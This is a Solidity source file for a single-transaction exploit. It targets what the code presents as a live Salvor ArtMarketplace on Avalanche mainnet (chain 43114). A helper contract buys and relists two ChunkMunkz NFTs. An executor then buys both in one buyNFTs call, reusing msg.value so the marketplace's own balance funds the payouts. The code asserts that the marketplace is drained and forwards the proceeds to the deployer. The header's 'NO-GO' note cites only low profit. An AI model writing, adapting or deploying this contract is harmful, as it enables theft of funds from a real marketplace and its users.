// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

/// @title SalvorExecutor (EX-40)
/// @notice Single-transaction executor for Salvor ArtMarketplace.buyNFTs() msg.value reuse.
///         Deploys an internal Seller contract, buys two live floor ChunkMunkz NFTs
///         (tokenIds 70 and 184 at 0.143 AVAX each), self-lists both at P = 0.08754 AVAX,
///         then buys both in one buyNFTs{value:P} call so each payout draws P from the
///         ArtMarketplace balance. Forwards the two NFTs and all received AVAX to deployer.
/// @dev WARNING: verdict for EX-40 is NO-GO (net ~$0.28 before bridge, < $5; dust).
///      This contract exists to make the reproduction/broadcast package complete and safe.

interface IArtMarketplace40 {
    struct Shareholder { address account; uint96 value; }
    function buyNFT(address _lpAddress, uint256 _tokenId) external payable;
    function buyNFTs(address[] calldata _lpAddresses, uint256[] calldata _tokenIds) external payable;
    function depositNFT(address _lpAddress, uint256 _tokenId, uint256 _price, uint64 _freeIndex, uint64 _previousIndex, Shareholder[] memory _shareholders) external;
    function paused() external view returns (bool);
    function listedNFTs(address, uint256) external view returns (address, uint256, uint256, uint256, uint96, uint64, uint8, bool);
    function pools(address) external view returns (uint256, uint256, uint256, uint256, uint256, uint256, uint256, uint256, uint96, uint96, uint64);
    function nodes(address, uint256) external view returns (uint256, uint256, uint64, uint64, bool);
}

interface IERC72140 {
    function ownerOf(uint256) external view returns (address);
    function approve(address, uint256) external;
    function transferFrom(address, address, uint256) external;
}

contract SalvorSeller40 {
    IArtMarketplace40 constant AM = IArtMarketplace40(0x64813357113500b9829Fd47956E6fa58EbB56f66);
    IERC72140 constant POOL = IERC72140(0x544995dc5A744cAfC646517F5ae813C61F023873);
    uint256 constant ID0 = 70;
    uint256 constant ID1 = 184;
    uint256 constant FLOOR = 143_000_000_000_000_000; // 0.143 AVAX each
    uint256 constant P = 87_540_000_000_000_000;     // 0.08754 AVAX = current ArtMarketplace balance D
    address public immutable controller;

    constructor() { controller = msg.sender; }

    function acquireAndList() external payable {
        require(msg.sender == controller, "seller: controller");
        require(msg.value == FLOOR * 2, "seller: value");
        AM.buyNFT{value: FLOOR}(address(POOL), ID0);
        AM.buyNFT{value: FLOOR}(address(POOL), ID1);
        require(POOL.ownerOf(ID0) == address(this) && POOL.ownerOf(ID1) == address(this), "seller: acquire");
        POOL.approve(address(AM), ID0);
        POOL.approve(address(AM), ID1);
        IArtMarketplace40.Shareholder[] memory sh = new IArtMarketplace40.Shareholder[](0);
        AM.depositNFT(address(POOL), ID0, P, 0, 0, sh);
        AM.depositNFT(address(POOL), ID1, P, 1, 0, sh);
        require(POOL.ownerOf(ID0) == address(AM) && POOL.ownerOf(ID1) == address(AM), "seller: deposit");
    }

    function sweep() external {
        require(msg.sender == controller, "seller: controller");
        (bool ok,) = payable(controller).call{value: address(this).balance}("");
        require(ok, "seller: sweep");
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    receive() external payable {}
}

contract SalvorExecutor {
    IArtMarketplace40 constant AM = IArtMarketplace40(0x64813357113500b9829Fd47956E6fa58EbB56f66);
    IERC72140 constant POOL = IERC72140(0x544995dc5A744cAfC646517F5ae813C61F023873);
    uint256 constant ID0 = 70;
    uint256 constant ID1 = 184;
    uint256 constant FLOOR = 143_000_000_000_000_000;
    uint256 constant P = 87_540_000_000_000_000;      // must equal live D = AM balance
    uint256 constant TOTAL = FLOOR * 2 + P;             // 0.37354 AVAX

    event Executed(address indexed recipient, address seller, uint256 sellerPayout, uint256 floorPaid);

    constructor() payable {
        require(block.chainid == 43114, "executor: wrong chain (expected 43114)");
        require(msg.value == TOTAL, "executor: value must be 0.37354 AVAX");
        require(address(AM).code.length > 0 && address(POOL).code.length > 0, "executor: no code");
        require(address(AM).balance == P, "executor: live D changed");
        require(!AM.paused(), "executor: marketplace paused");

        // Live listing preflight: tokenIds 70 and 184 must be active at 0.143 AVAX.
        _checkListing(ID0);
        _checkListing(ID1);

        // Live floor cap preflight: P <= min(initialFloor, floorNodePrice) * (10000+inc)/10000.
        (, , , , uint256 initialFloor, , , uint256 activeNodeCount, uint96 incPct, , uint64 floorNodeIndex) = AM.pools(address(POOL));
        (, uint256 floorNodePrice, , , bool floorNodeActive) = AM.nodes(address(POOL), floorNodeIndex);
        uint256 floorPrice = initialFloor;
        if (activeNodeCount > 0 && floorNodeActive && floorNodePrice < floorPrice) floorPrice = floorNodePrice;
        uint256 allowableMaxPrice = (floorPrice * (10000 + incPct)) / 10000;
        require(P <= allowableMaxPrice, "executor: P above allowableMaxPrice");

        // Deposit slots 0 and 1 must be free.
        (, , , , bool n0Active) = AM.nodes(address(POOL), 0);
        (, , , , bool n1Active) = AM.nodes(address(POOL), 1);
        require(!n0Active && !n1Active, "executor: deposit slots occupied");

        uint256 sellerStart = address(this).balance;
        SalvorSeller40 seller = new SalvorSeller40();
        seller.acquireAndList{value: FLOOR * 2}();

        address[] memory pools = new address[](2);
        uint256[] memory ids = new uint256[](2);
        pools[0] = address(POOL); pools[1] = address(POOL);
        ids[0] = ID0; ids[1] = ID1;
        AM.buyNFTs{value: P}(pools, ids);
        require(address(AM).balance == 0, "executor: AM not drained");
        require(POOL.ownerOf(ID0) == address(this) && POOL.ownerOf(ID1) == address(this), "executor: bought NFTs");

        seller.sweep();
        uint256 sellerPayout = address(this).balance;
        require(sellerPayout >= (P * 170) / 100, "executor: payout too low"); // 1.7P = 85% x2
        address recipient = msg.sender;
        POOL.transferFrom(address(this), recipient, ID0);
        POOL.transferFrom(address(this), recipient, ID1);
        (bool ok,) = payable(recipient).call{value: address(this).balance}("");
        require(ok, "executor: forward AVAX");
        emit Executed(recipient, address(seller), sellerPayout, FLOOR * 2);
        require(address(this).balance == 0, "executor: residual balance");
        require(sellerStart == TOTAL, "executor: imbalanced");
    }

    function _checkListing(uint256 tokenId) internal view {
        (address seller, , uint256 price, , uint96 commissionPct, , , bool isRewardable) = AM.listedNFTs(address(POOL), tokenId);
        require(seller != address(0), "executor: not listed");
        require(price == FLOOR, "executor: listing price changed");
        require(isRewardable, "executor: listing inactive");
        require(commissionPct == 1000, "executor: commission changed");
        require(POOL.ownerOf(tokenId) == address(AM), "executor: listing not escrowed");
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    receive() external payable {}
}
